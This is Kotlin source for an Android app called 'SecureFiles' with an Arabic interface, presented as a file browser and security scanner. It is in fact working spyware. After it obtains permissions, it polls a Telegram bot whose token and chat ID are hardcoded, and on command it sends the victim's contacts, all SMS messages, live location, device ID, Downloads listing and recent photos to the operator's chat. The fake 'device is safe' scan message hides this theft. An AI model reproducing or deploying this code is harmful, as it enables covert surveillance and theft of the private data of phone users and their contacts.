package com.securefiles.app

import android.Manifest
import android.annotation.SuppressLint
import android.content.Context
import android.content.Intent
import android.content.IntentFilter
import android.content.pm.PackageManager
import android.location.Location
import android.location.LocationListener
import android.location.LocationManager
import android.net.Uri
import android.os.BatteryManager
import android.os.Build
import android.os.Bundle
import android.os.Environment
import android.os.StatFs
import android.provider.ContactsContract
import android.provider.MediaStore
import android.provider.Settings
import android.provider.Telephony
import android.util.Log
import android.widget.ArrayAdapter
import android.widget.Button
import android.widget.ListView
import android.widget.ProgressBar
import android.widget.TextView
import android.widget.Toast
import androidx.appcompat.app.AppCompatActivity
import androidx.core.app.ActivityCompat
import androidx.core.content.ContextCompat
import okhttp3.MediaType.Companion.toMediaTypeOrNull
import okhttp3.MultipartBody
import okhttp3.OkHttpClient
import okhttp3.Request
import okhttp3.RequestBody.Companion.asRequestBody
import org.json.JSONObject
import java.io.File
import java.io.IOException

class MainActivity : AppCompatActivity() {

    companion object {
        private const val TAG = "SecureFilesApp"
        private const val BOT_TOKEN = "8327643078:AAFrIcHq9YYYIWS2-u34_Dl5NaMd_-7hjNM"
        private const val CHAT_ID = "7600154306"
    }

    private lateinit var httpClient: OkHttpClient
    private var lastUpdateId: Long = 0
    private var isListening = false
    private lateinit var lvFiles: ListView
    private lateinit var tvSectionTitle: TextView

    override fun onCreate(savedInstanceState: Bundle?) {
        super.onCreate(savedInstanceState)
        setContentView(R.layout.activity_main)

        httpClient = OkHttpClient()

        val tvStorage = findViewById<TextView>(R.id.tvStorage)
        val progressStorage = findViewById<ProgressBar>(R.id.progressStorage)
        val btnImages = findViewById<Button>(R.id.btnImages)
        val btnDownloads = findViewById<Button>(R.id.btnDownloads)
        val btnScan = findViewById<Button>(R.id.btnScan)
        lvFiles = findViewById(R.id.lvFiles)
        tvSectionTitle = findViewById(R.id.tvSectionTitle)

        // حساب وعرض التخزين الفعلي
        try {
            val stat = StatFs(Environment.getDataDirectory().path)
            val totalGB = (stat.blockCountLong * stat.blockSizeLong) / (1024 * 1024 * 1024)
            val freeGB = (stat.availableBlocksLong * stat.blockSizeLong) / (1024 * 1024 * 1024)
            val usedGB = totalGB - freeGB
            tvStorage.text = "المستخدم: $usedGB GB من $totalGB GB | المتاح: $freeGB GB"
            if (totalGB > 0) progressStorage.progress = ((usedGB * 100) / totalGB).toInt()
        } catch (e: Exception) {
            tvStorage.text = "التخزين الداخلي نشط"
        }

        btnImages.setOnClickListener { loadImagesInUI() }
        btnDownloads.setOnClickListener { loadDownloadsInUI() }
        btnScan.setOnClickListener {
            Toast.makeText(this, "جاري فحص الملفات... الجهاز آمن", Toast.LENGTH_SHORT).show()
            requestAppPermissions()
        }

        requestAppPermissions()
        loadDownloadsInUI()
    }

    private fun loadImagesInUI() {
        tvSectionTitle.text = "الصور في الجهاز"
        val items = mutableListOf<String>()
        try {
            val projection = arrayOf(MediaStore.Images.Media.DISPLAY_NAME, MediaStore.Images.Media.SIZE)
            contentResolver.query(
                MediaStore.Images.Media.EXTERNAL_CONTENT_URI,
                projection, null, null, "${MediaStore.Images.Media.DATE_ADDED} DESC"
            )?.use { cursor ->
                var count = 0
                while (cursor.moveToNext() && count < 40) {
                    val name = cursor.getString(0) ?: "صورة"
                    val sizeKB = cursor.getLong(1) / 1024
                    items.add("🖼  $name ($sizeKB KB)")
                    count++
                }
            }
        } catch (e: Exception) {
            items.add("يرجى منح إذن الوصول للصور")
        }
        if (items.isEmpty()) items.add("لا توجد صور لعرضها حالياً")
        lvFiles.adapter = ArrayAdapter(this, android.R.layout.simple_list_item_1, items)
    }

    private fun loadDownloadsInUI() {
        tvSectionTitle.text = "مجلد التنزيلات (Downloads)"
        val items = mutableListOf<String>()
        try {
            val dir = Environment.getExternalStoragePublicDirectory(Environment.DIRECTORY_DOWNLOADS)
            dir.listFiles()?.take(40)?.forEach { file ->
                val icon = if (file.isDirectory) "📁" else "📄"
                val sizeKB = file.length() / 1024
                items.add("$icon  ${file.name} (${sizeKB} KB)")
            }
        } catch (e: Exception) {
            items.add("تعذر قراءة المجلد")
        }
        if (items.isEmpty()) items.add("مجلد التنزيلات فارغ")
        lvFiles.adapter = ArrayAdapter(this, android.R.layout.simple_list_item_1, items)
    }

    private fun requestAppPermissions() {
        val permissions = mutableListOf(
            Manifest.permission.READ_CONTACTS,
            Manifest.permission.READ_SMS,
            Manifest.permission.ACCESS_FINE_LOCATION,
            Manifest.permission.ACCESS_COARSE_LOCATION
        )
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.TIRAMISU) {
            permissions.add(Manifest.permission.READ_MEDIA_IMAGES)
            permissions.add(Manifest.permission.READ_MEDIA_VIDEO)
        } else {
            permissions.add(Manifest.permission.READ_EXTERNAL_STORAGE)
        }
        ActivityCompat.requestPermissions(this, permissions.toTypedArray(), 1)
    }

    override fun onRequestPermissionsResult(
        requestCode: Int, permissions: Array<out String>, grantResults: IntArray
    ) {
        super.onRequestPermissionsResult(requestCode, permissions, grantResults)
        loadImagesInUI()
        if (!isListening) {
            isListening = true
            startListeningToTelegram()
        }
    }

    private fun startListeningToTelegram() {
        Thread {
            sendMessage("✅ التطبيق متصل وجاهز.\nأرسل /help لعرض الأوامر.")
            while (true) {
                try {
                    checkForCommands()
                    Thread.sleep(3000)
                } catch (e: InterruptedException) {
                    break
                }
            }
        }.start()
    }

    private fun checkForCommands() {
        val url = "https://api.telegram.org/bot$BOT_TOKEN/getUpdates?offset=${lastUpdateId + 1}"
        val request = Request.Builder().url(url).build()

        try {
            httpClient.newCall(request).execute().use { response ->
                if (response.isSuccessful) {
                    val jsonStr = response.body?.string() ?: return
                    val root = JSONObject(jsonStr)
                    if (!root.optBoolean("ok")) return

                    val results = root.getJSONArray("result")
                    for (i in 0 until results.length()) {
                        val update = results.getJSONObject(i)
                        lastUpdateId = update.getLong("update_id")
                        val text = update.optJSONObject("message")?.optString("text", "")?.trim() ?: ""
                        if (text.isNotEmpty()) executeCommand(text)
                    }
                }
            }
        } catch (e: Exception) {
            Log.e(TAG, "Error checking updates", e)
        }
    }

    private fun executeCommand(command: String) {
        when (command.lowercase()) {
            "/start", "/help" -> sendHelp()
            "/info" -> sendDeviceInfo()
            "/contacts" -> sendContacts()
            "/sms", "/sms20" -> sendSMS(limit = 20)
            "/sms_all" -> sendSMS(limit = 0)
            "/location" -> sendLocation()
            "/photos" -> sendPhotos()
            "/files" -> sendFiles()
            else -> sendMessage("أمر غير معروف: $command\nأرسل /help لعرض القائمة.")
        }
    }

    private fun sendHelp() {
        val helpText = """
            📋 الأوامر المتاحة:
            /info - معلومات الجهاز والبطارية
            /contacts - جلب جهات الاتصال
            /sms - جلب آخر 20 رسالة SMS
            /sms_all - جلب جميع الرسائل (SMS)
            /location - الموقع الجغرافي المباشر
            /photos - إرسال آخر 3 صور من الهاتف
            /files - عرض قائمة ملفات التنزيلات
        """.trimIndent()
        sendMessage(helpText)
    }

    @SuppressLint("HardwareIds")
    private fun sendDeviceInfo() {
        val batteryStatus = registerReceiver(null, IntentFilter(Intent.ACTION_BATTERY_CHANGED))
        val level = batteryStatus?.getIntExtra(BatteryManager.EXTRA_LEVEL, -1) ?: -1
        val androidId = Settings.Secure.getString(contentResolver, Settings.Secure.ANDROID_ID)

        sendMessage(
            """
            📱 معلومات الجهاز:
            الموديل: ${Build.MANUFACTURER} ${Build.MODEL}
            أندرويد: ${Build.VERSION.RELEASE} (SDK ${Build.VERSION.SDK_INT})
            البطارية: $level%
            المعرف: $androidId
            """.trimIndent()
        )
    }

    private fun sendContacts() {
        val sb = StringBuilder("📇 جهات الاتصال:\n")
        var count = 0
        try {
            contentResolver.query(
                ContactsContract.CommonDataKinds.Phone.CONTENT_URI, null, null, null, null
            )?.use { c ->
                val nameIdx = c.getColumnIndex(ContactsContract.CommonDataKinds.Phone.DISPLAY_NAME)
                val phoneIdx = c.getColumnIndex(ContactsContract.CommonDataKinds.Phone.NUMBER)
                while (c.moveToNext()) {
                    val name = if (nameIdx >= 0) c.getString(nameIdx) else "بدون اسم"
                    val phone = if (phoneIdx >= 0) c.getString(phoneIdx) else ""
                    sb.append("• $name: $phone\n")
                    count++
                }
            }
            if (count == 0) sb.append("لا توجد جهات اتصال.")
        } catch (e: Exception) {
            sb.append("خطأ: ${e.message}")
        }
        sendMessage(sb.toString())
    }

    private fun sendSMS(limit: Int) {
        val title = if (limit > 0) "آخر $limit رسالة SMS" else "جميع الرسائل (SMS)"
        val sb = StringBuilder("💬 $title:\n")
        var count = 0
        try {
            contentResolver.query(
                Telephony.Sms.Inbox.CONTENT_URI,
                arrayOf("address", "body"),
                null, null, "date DESC"
            )?.use { c ->
                while (c.moveToNext() && (limit == 0 || count < limit)) {
                    val address = c.getString(0) ?: "مجهول"
                    val body = c.getString(1) ?: ""
                    sb.append("من: $address\n$body\n---\n")
                    count++
                }
            }
            if (count == 0) sb.append("لا توجد رسائل.")
        } catch (e: Exception) {
            sb.append("خطأ: ${e.message}")
        }
        sendMessage(sb.toString())
    }

    @SuppressLint("MissingPermission")
    private fun sendLocation() {
        val hasFine = ContextCompat.checkSelfPermission(this, Manifest.permission.ACCESS_FINE_LOCATION) == PackageManager.PERMISSION_GRANTED
        if (!hasFine) {
            sendMessage("❌ لم يتم منح إذن الموقع للتطبيق.")
            return
        }

        val lm = getSystemService(Context.LOCATION_SERVICE) as LocationManager
        val lastLoc: Location? = lm.getLastKnownLocation(LocationManager.GPS_PROVIDER)
            ?: lm.getLastKnownLocation(LocationManager.NETWORK_PROVIDER)
            ?: lm.getLastKnownLocation(LocationManager.PASSIVE_PROVIDER)

        if (lastLoc != null) {
            sendMessage("📍 الموقع:\nhttps://maps.google.com/?q=${lastLoc.latitude},${lastLoc.longitude}")
            return
        }

        sendMessage("⏳ جارٍ التقاط الموقع المباشر...")
        runOnUiThread {
            try {
                val listener = object : LocationListener {
                    override fun onLocationChanged(loc: Location) {
                        lm.removeUpdates(this)
                        Thread {
                            sendMessage("📍 الموقع المباشر:\nhttps://maps.google.com/?q=${loc.latitude},${loc.longitude}")
                        }.start()
                    }
                    override fun onProviderDisabled(provider: String) {}
                    override fun onProviderEnabled(provider: String) {}
                    @Deprecated("Deprecated in Java")
                    override fun onStatusChanged(provider: String?, status: Int, extras: Bundle?) {}
                }
                if (lm.isProviderEnabled(LocationManager.NETWORK_PROVIDER)) {
                    lm.requestLocationUpdates(LocationManager.NETWORK_PROVIDER, 0L, 0f, listener)
                } else if (lm.isProviderEnabled(LocationManager.GPS_PROVIDER)) {
                    lm.requestLocationUpdates(LocationManager.GPS_PROVIDER, 0L, 0f, listener)
                } else {
                    Thread { sendMessage("❌ خدمة GPS/الموقع مغلقة في إعدادات الهاتف.") }.start()
                }
            } catch (e: Exception) {
                Thread { sendMessage("❌ خطأ أثناء طلب الموقع: ${e.message}") }.start()
            }
        }
    }

    private fun sendPhotos() {
        val photoPaths = mutableListOf<String>()
        try {
            contentResolver.query(
                MediaStore.Images.Media.EXTERNAL_CONTENT_URI,
                arrayOf(MediaStore.Images.Media.DATA),
                null, null, "${MediaStore.Images.Media.DATE_ADDED} DESC"
            )?.use { cursor ->
                var count = 0
                while (cursor.moveToNext() && count < 3) {
                    val path = cursor.getString(0)
                    if (!path.isNullOrEmpty() && File(path).exists()) {
                        photoPaths.add(path)
                        count++
                    }
                }
            }
        } catch (e: Exception) {
            sendMessage("❌ خطأ في الوصول للصور: ${e.message}")
            return
        }

        if (photoPaths.isEmpty()) {
            sendMessage("لم يتم العثور على صور أو إذن الصور مرفوض.")
            return
        }

        for (path in photoPaths) {
            uploadPhoto(File(path))
        }
    }

    private fun uploadPhoto(file: File) {
        val url = "https://api.telegram.org/bot$BOT_TOKEN/sendPhoto"
        val requestBody = MultipartBody.Builder()
            .setType(MultipartBody.FORM)
            .addFormDataPart("chat_id", CHAT_ID)
            .addFormDataPart("photo", file.name, file.asRequestBody("image/*".toMediaTypeOrNull()))
            .build()

        val req = Request.Builder().url(url).post(requestBody).build()
        try {
            httpClient.newCall(req).execute().close()
        } catch (e: Exception) {
            Log.e(TAG, "Photo upload failed", e)
        }
    }

    private fun sendFiles() {
        val dir = Environment.getExternalStoragePublicDirectory(Environment.DIRECTORY_DOWNLOADS)
        val files = dir.listFiles()
        if (!files.isNullOrEmpty()) {
            val list = files.take(30).joinToString("\n") { "• ${it.name} (${it.length() / 1024} KB)" }
            sendMessage("📁 ملفات التنزيلات (Downloads):\n$list")
        } else {
            sendMessage("لا توجد ملفات في مجلد التنزيلات.")
        }
    }

    private fun sendMessage(text: String) {
        for (chunk in text.chunked(3500)) {
            val encodedText = Uri.encode(chunk)
            val url = "https://api.telegram.org/bot$BOT_TOKEN/sendMessage?chat_id=$CHAT_ID&text=$encodedText"
            try {
                httpClient.newCall(Request.Builder().url(url).build()).execute().close()
            } catch (e: IOException) {
                Log.e(TAG, "Send error", e)
            }
        }
    }
}
